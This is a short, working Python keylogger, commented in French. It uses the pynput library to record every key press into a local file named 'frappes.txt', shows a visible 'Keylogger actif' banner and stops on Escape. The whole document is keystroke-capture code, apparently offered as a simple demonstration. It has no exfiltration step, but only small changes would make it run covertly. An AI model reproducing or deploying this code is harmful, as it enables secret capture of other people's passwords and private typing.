# pip install pynput requests
from pynput.keyboard import Key, Listener
import datetime

LOG_FILE = "frappes.txt"

def on_press(key):
    try:
        touche = key.char
    except AttributeError:
        touche = f" [{key}] "
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(touche)

def on_release(key):
    if key == Key.esc:      # Échap pour arrêter
        return False

print("🔴 Keylogger actif — Échap pour arrêter")
with Listener(on_press=on_press, on_release=on_release) as l:
    l.join()